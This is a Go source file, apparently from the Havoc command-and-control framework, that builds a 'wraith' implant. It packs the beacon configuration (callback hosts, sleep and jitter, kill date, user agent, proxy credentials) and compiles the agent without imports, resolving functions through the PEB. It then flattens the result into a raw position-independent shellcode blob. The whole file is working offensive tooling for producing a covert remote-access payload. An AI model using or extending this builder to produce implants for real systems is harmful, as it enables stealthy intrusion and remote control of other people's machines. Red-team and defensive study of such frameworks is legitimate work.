package builder

import (
	"bytes"
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"path"
	"sort"
	"strconv"
	"strings"

	"Havoc/pkg/common"
	"Havoc/pkg/common/packer"
	"Havoc/pkg/handlers"
	"Havoc/pkg/logger"
	"Havoc/pkg/utils"
	"Havoc/pkg/win32"
)

// NewWraithBuilder creates a builder for the wraith payload.
// the wraith is a minimal pic agent that speaks the demon wire protocol.
// it has no post exploitation capabilities by design, operators extend it
// themselves. everything it needs is resolved through the peb at runtime
// which keeps the compiled image free of any import table.
func NewWraithBuilder(config BuilderConfig) *Builder {
	var builder = NewBuilder(config)

	builder.payloadName = "wraith"
	builder.mainSource  = "src/Wraith.c"
	builder.sourcePath = utils.GetTeamserverPath() + "/" + PayloadDir + "/Wraith"

	builder.compilerOptions.SourceDirs = []string{
		"src/core",
		"src/crypt",
		"src/main",
	}

	// the wraith only knows the dll entry. exe/service formats get rejected
	// at dispatch level already but zeroing them makes an accidental build
	// fail loudly instead of pulling demon mains into the compile
	builder.compilerOptions.Main.Dll = "src/main/MainDll.c"
	builder.compilerOptions.Main.Exe = ""
	builder.compilerOptions.Main.Svc = ""

	// the flat pic build wants no -fPIC. on x64 pe the default codegen is
	// fully rip relative already and -fPIC only adds .refptr indirection
	// slots that would need base relocations at load time. jump tables
	// are absolute too so they go as well
	for i := range builder.compilerOptions.CFlags {
		builder.compilerOptions.CFlags[i] = strings.Replace(
			builder.compilerOptions.CFlags[i], "-fPIC", "-fno-jump-tables", 1,
		)
	}

	return builder
}

// newPayloadBuilder returns a fresh builder of the same kind. used by the
// raw binary path which compiles an inner dll first
func (b *Builder) newPayloadBuilder(config BuilderConfig) *Builder {
	if b.payloadName == "wraith" {
		return NewWraithBuilder(config)
	}

	return NewBuilder(config)
}

// WraithPatchConfig packs the config blob that gets baked into the wraith
// image. the listener part is byte identical to the demon config layout so
// the agent can parse it with the same parser the demon uses.
//
//	[ Sleep        ] int32
//	[ Jitter       ] int32
//	[ KillDate     ] int64
//	[ WorkingHours ] int32
//	[ Method       ] wstring
//	[ Rotation     ] int32
//	[ HostCount    ] int32
//	  [ Host       ] wstring
//	  [ Port       ] int32
//	[ Secure       ] int32
//	[ UserAgent    ] wstring
//	[ HeaderCount  ] int32
//	  [ Header     ] wstring
//	[ UriCount     ] int32
//	  [ Uri        ] wstring
//	[ ProxyEnabled ] int32
//	  [ Url/User/Pw ] wstring
func (b *Builder) WraithPatchConfig() ([]byte, error) {
	var (
		WraithConfig = packer.NewPacker(nil, nil)
		ConfigSleep  int
		ConfigJitter int
		err          error
	)

	logger.Debug(b.config.Config)

	if val, ok := b.config.Config["Sleep"].(string); ok {
		ConfigSleep, err = strconv.Atoi(val)
		if err != nil {
			if !b.silent {
				b.SendConsoleMessage("Error", "failed to convert Sleep string to int: "+err.Error())
			}
			return nil, err
		}
	} else {
		ConfigSleep = 30
	}

	if val, ok := b.config.Config["Jitter"].(string); ok {
		ConfigJitter, err = strconv.Atoi(val)
		if err != nil {
			if !b.silent {
				b.SendConsoleMessage("Error", "failed to convert Jitter string to int: "+err.Error())
			}
			return nil, err
		}
		if ConfigJitter < 0 || ConfigJitter > 100 {
			return nil, errors.New("Jitter has to be between 0 and 100")
		}
	}

	WraithConfig.AddInt(ConfigSleep)
	WraithConfig.AddInt(ConfigJitter)

	switch b.config.ListenerType {
	case handlers.LISTENER_HTTP:
		var (
			Config = b.config.ListenerConfig.(*handlers.HTTP)
			Port   int
		)

		Port, err = strconv.Atoi(Config.Config.PortConn)
		if Config.Config.PortConn != "" && err != nil {
			return nil, errors.New("Failed to parse the PortConn: " + Config.Config.PortConn)
		} else if Config.Config.PortConn == "" {
			Port, err = strconv.Atoi(Config.Config.PortBind)
			if err != nil {
				return nil, errors.New("Failed to parse the PortBind: " + Config.Config.PortBind)
			}
		}

		WraithConfig.AddInt64(Config.Config.KillDate)

		WorkingHours, err := common.ParseWorkingHours(Config.Config.WorkingHours)
		if err != nil {
			return nil, err
		}

		WraithConfig.AddInt32(WorkingHours)
		WraithConfig.AddWString("POST")

		// the wraith picks a random host on every request so the rotation
		// setting does not matter for it. still packed to keep the layout
		// identical to the demon config
		switch Config.Config.HostRotation {
		case "round-robin":
			WraithConfig.AddInt(0)
			break

		default:
			WraithConfig.AddInt(1)
			break
		}

		WraithConfig.AddInt(len(Config.Config.Hosts))
		for _, host := range Config.Config.Hosts {
			var HostPort []string

			HostPort = strings.Split(host, ":")
			host = HostPort[0]
			if len(HostPort) > 1 {
				/* seems like we specified host:port */
				var (
					Host = HostPort[0]
					Port int
				)

				if val, err := strconv.Atoi(HostPort[1]); err == nil {
					Port = val
				} else {
					logger.Error("Failed convert Port string to int: " + err.Error())
					return nil, err
				}

				WraithConfig.AddWString(common.GetInterfaceIpv4Addr(Host))
				WraithConfig.AddInt(Port)
			} else {
				/* seems like we specified host only. append the listener bind port to it */
				WraithConfig.AddWString(common.GetInterfaceIpv4Addr(HostPort[0]))
				WraithConfig.AddInt(Port)
			}
		}

		if Config.Config.Secure {
			WraithConfig.AddInt(win32.TRUE)
		} else {
			WraithConfig.AddInt(win32.FALSE)
		}
		WraithConfig.AddWString(Config.Config.UserAgent)

		if len(Config.Config.Headers) == 0 {
			if len(Config.Config.HostHeader) > 0 {
				WraithConfig.AddInt(2)
				WraithConfig.AddWString("Content-type: */*")
				WraithConfig.AddWString("Host: " + Config.Config.HostHeader)
			} else {
				WraithConfig.AddInt(1)
				WraithConfig.AddWString("Content-type: */*")
			}
		} else {
			if len(Config.Config.HostHeader) > 0 {
				Config.Config.Headers = append(Config.Config.Headers, "Host: "+Config.Config.HostHeader)
			}

			WraithConfig.AddInt(len(Config.Config.Headers))
			for _, headers := range Config.Config.Headers {
				WraithConfig.AddWString(headers)
			}
		}

		if len(Config.Config.Uris) == 0 {
			WraithConfig.AddInt(1)
			WraithConfig.AddWString("/")
		} else {
			WraithConfig.AddInt(len(Config.Config.Uris))
			for _, uri := range Config.Config.Uris {
				WraithConfig.AddWString(uri)
			}
		}

		// adding proxy connection info
		if Config.Config.Proxy.Enabled {
			WraithConfig.AddInt(win32.TRUE)

			var ProxyUrl = fmt.Sprintf("%v://%v:%v", Config.Config.Proxy.Type, Config.Config.Proxy.Host, Config.Config.Proxy.Port)

			WraithConfig.AddWString(ProxyUrl)
			WraithConfig.AddWString(Config.Config.Proxy.Username)
			WraithConfig.AddWString(Config.Config.Proxy.Password)
		} else {
			WraithConfig.AddInt(win32.FALSE)
		}

		break

	default:
		return nil, errors.New("the wraith only speaks http(s) at the moment")
	}

	return WraithConfig.Buffer(), nil
}

// WraithBuildRaw compiles the flat position independent blob.
//
// one gcc invocation compiles the agent sources plus the entry stub and
// links a minimal pe container. the container is only a transport for the
// code: the extraction below flattens the initialized sections into one
// contiguous blob with the entry stub at offset zero.
//
// the extraction is strict on purpose: any base relocation or import
// directory means something baked a fixed address into the image and the
// blob would crash anywhere except at the link base. that is a build
// failure, not a warning.
func (b *Builder) WraithBuildRaw() bool {
	var (
		CompileCommand string
		OutputPath     string
	)

	OutputPath = b.CompileDir + "wraith_pic.exe"

	// add compiler
	if b.config.Arch == ARCHITECTURE_X64 {
		CompileCommand += "\"" + b.compilerOptions.Config.Compiler64 + "\" "
	} else {
		CompileCommand += "\"" + b.compilerOptions.Config.Compiler86 + "\" "
	}

	// agent sources. the dll entry and the exe/service mains stay out
	for _, dir := range []string{"src/core", "src/crypt"} {
		files, err := os.ReadDir(b.sourcePath + "/" + dir)
		if err != nil {
			logger.Error(err)
			return false
		}

		for _, f := range files {
			if path.Ext(f.Name()) == ".c" {
				CompileCommand += dir + "/" + f.Name() + " "
			}
		}
	}

	// the flat entry stub + the agent main
	CompileCommand += "src/asm/Entry.s src/Wraith.c "

	// include directories
	for _, dir := range b.compilerOptions.IncludeDirs {
		CompileCommand += "-I" + dir + " "
	}

	// cflags
	CompileCommand += strings.Join(b.compilerOptions.CFlags, " ")

	// defines
	CompileCommand += " -D" + "TRANSPORT_HTTP"

	for _, define := range b.compilerOptions.Defines {
		CompileCommand += " -D" + define + " "
	}

	// the flat link. everything lands in one image, no crt, no imports
	CompileCommand += " -nostdlib -mwindows -Wl,--no-seh,--enable-stdcall-fixup,--gc-sections,--disable-runtime-pseudo-reloc -e WraithPicEntry -o " + OutputPath

	if !b.silent {
		b.SendConsoleMessage("Info", "compiling flat pic image")
	}

	if !b.CompileCmd(CompileCommand) {
		return false
	}

	Image, err := os.ReadFile(OutputPath)
	if err != nil {
		logger.Error("couldn't read the pic image: " + err.Error())
		return false
	}

	Blob, err := WraithExtractBlob(Image)
	if err != nil {
		if !b.silent {
			b.SendConsoleMessage("Error", "pic extraction failed: "+err.Error())
		}
		return false
	}

	if !b.silent {
		b.SendConsoleMessage("Info", fmt.Sprintf("flat pic payload [%v bytes]", len(Blob)))
	}

	b.preBytes = Blob

	os.Remove(OutputPath)

	return true
}

// WraithExtractBlob flattens the linked pe image into the raw blob.
// all initialized sections get concatenated in virtual address order
// with the first section at offset zero. the entry stub is placed first
// by the .text$0000 section name so the entry point sits at offset zero.
//
// the extraction is strict on purpose: base relocations or a real import
// directory mean something baked a fixed address into the image and the
// blob would crash anywhere except at the link base. that is a build
// failure, not a warning. an import directory that only contains the
// empty descriptor table the linker synthesizes is ignored.
func WraithExtractBlob(Image []byte) ([]byte, error) {
	type SectionT struct {
		Name           string
		VirtualAddress uint32
		VirtualSize    uint32
		RawSize        uint32
		PointerToRaw   uint32
		Characteristics uint32
	}

	if len(Image) < 0x40 || Image[0] != 'M' || Image[1] != 'Z' {
		return nil, errors.New("not a pe image")
	}

	Lfanew := binary.LittleEndian.Uint32(Image[0x3C:0x40])
	if Lfanew+24 > uint32(len(Image)) || string(Image[Lfanew:Lfanew+4]) != "PE\x00\x00" {
		return nil, errors.New("no pe signature")
	}

	OptHeader := Lfanew + 24
	if binary.LittleEndian.Uint16(Image[OptHeader:OptHeader+2]) != 0x20B {
		return nil, errors.New("not a pe32+ image")
	}

	EntryRva := binary.LittleEndian.Uint32(Image[OptHeader+16 : OptHeader+20])
	DataDir := OptHeader + 112

	NumberOfSections := binary.LittleEndian.Uint16(Image[Lfanew+6 : Lfanew+8])
	SizeOfOptional := binary.LittleEndian.Uint16(Image[Lfanew+20 : Lfanew+22])
	SectionTable := OptHeader + uint32(SizeOfOptional)

	var Sections []SectionT
	for i := uint16(0); i < NumberOfSections; i++ {
		Section := Image[SectionTable+40*uint32(i) : SectionTable+40*(uint32(i)+1)]

		Sections = append(Sections, SectionT{
			Name:           string(bytes.TrimRight(Section[0:8], "\x00")),
			VirtualSize:    binary.LittleEndian.Uint32(Section[8:12]),
			VirtualAddress: binary.LittleEndian.Uint32(Section[12:16]),
			RawSize:        binary.LittleEndian.Uint32(Section[16:20]),
			PointerToRaw:   binary.LittleEndian.Uint32(Section[20:24]),
			Characteristics: binary.LittleEndian.Uint32(Section[36:40]),
		})
	}

	rvaToOffset := func(Rva uint32) int64 {
		for _, Section := range Sections {
			if Section.VirtualAddress <= Rva && Rva < Section.VirtualAddress+max(Section.VirtualSize, 0x1000) {
				return int64(Section.PointerToRaw + (Rva - Section.VirtualAddress))
			}
		}
		return -1
	}

	// data directory slot 1 is the import directory. slot 0 is the export
	// one and older binutils fill that with the entry symbol when linking
	// with -e, so reading the wrong slot looks like a phantom import
	ImportRva := binary.LittleEndian.Uint32(Image[DataDir+8 : DataDir+12])
	ImportSize := binary.LittleEndian.Uint32(Image[DataDir+12 : DataDir+16])
	if ImportRva != 0 && ImportSize != 0 {
		ImportOff := rvaToOffset(ImportRva)
		if ImportOff < 0 || ImportOff+20 > int64(len(Image)) {
			return nil, errors.New("the import directory is not readable")
		}

		// the first descriptor being all zero means the table only
		// contains the terminator. the blob never references .idata
		// anyway so an empty table is fine
		Descriptor := Image[ImportOff : ImportOff+20]
		Empty := true
		for _, B := range Descriptor {
			if B != 0 {
				Empty = false
				break
			}
		}

		if !Empty {
			return nil, errors.New("the image has a real import directory")
		}

		logger.Debug("wraith pic: empty import table, ignored")
	}

	RelocRva := binary.LittleEndian.Uint32(Image[DataDir+8*5 : DataDir+8*5+4])
	RelocSize := binary.LittleEndian.Uint32(Image[DataDir+8*5+4 : DataDir+8*5+8])
	if RelocRva != 0 && RelocSize != 0 {
		return nil, errors.New("the image has base relocations. it is not position independent")
	}

	// link time only sections never make it into the blob
	Skip := map[string]bool{
		".reloc": true, ".idata": true, ".edata": true,
		".pdata": true, ".xdata": true, ".rsrc": true, ".debug": true,
	}

	var Keep []SectionT
	for _, Section := range Sections {
		if !Skip[Section.Name] && Section.RawSize > 0 {
			Keep = append(Keep, Section)
		}
	}

	if len(Keep) == 0 {
		return nil, errors.New("nothing to extract")
	}

	// lowest virtual address first
	sort.Slice(Keep, func(i, j int) bool {
		return Keep[i].VirtualAddress < Keep[j].VirtualAddress
	})

	FirstVa := Keep[0].VirtualAddress
	if EntryRva != FirstVa {
		return nil, errors.New("the entry point is not at the start of the blob")
	}

	var Blob []byte
	Current := FirstVa

	for _, Section := range Keep {
		// pad the gap so the rvas line up inside the blob
		Blob = append(Blob, make([]byte, Section.VirtualAddress-Current)...)
		Blob = append(Blob, Image[Section.PointerToRaw:Section.PointerToRaw+Section.RawSize]...)
		Current = Section.VirtualAddress + Section.RawSize
	}

	// the agent turns the writable span of the image readwrite for its
	// init and puts it back afterwards, which keeps the blob working on
	// read + execute only mappings. the span gets baked into the entry
	// stub by replacing the two marker quad words it carries
	var (
		DataFirst uint32
		DataEnd   uint32
	)

	for _, Section := range Keep {
		if Section.Characteristics&0x80000000 == 0 {
			continue
		}

		End := Section.VirtualAddress + Section.VirtualSize
		if End < Section.VirtualAddress+Section.RawSize {
			End = Section.VirtualAddress + Section.RawSize
		}

		if DataFirst == 0 || Section.VirtualAddress < DataFirst {
			DataFirst = Section.VirtualAddress
		}
		if End > DataEnd {
			DataEnd = End
		}
	}

	Patch := func(Magic uint64, Value uint64) error {
		Needle := make([]byte, 8)
		binary.LittleEndian.PutUint64(Needle, Magic)

		At := bytes.Index(Blob, Needle)
		if At < 0 || bytes.Contains(Blob[At+1:], Needle) {
			return errors.New("the entry stub markers are missing or duplicated")
		}

		binary.LittleEndian.PutUint64(Blob[At:At+8], Value)
		return nil
	}

	DataOffset := uint64(0)
	DataLength := uint64(0)
	if DataFirst != 0 {
		DataOffset = uint64(DataFirst - FirstVa)
		DataLength = uint64(DataEnd - DataFirst)
	}

	if err := Patch(0xdeadc0de00000ff1, DataOffset); err != nil {
		return nil, err
	}
	if err := Patch(0xdeadc0de00000ff2, DataLength); err != nil {
		return nil, err
	}

	return Blob, nil
}
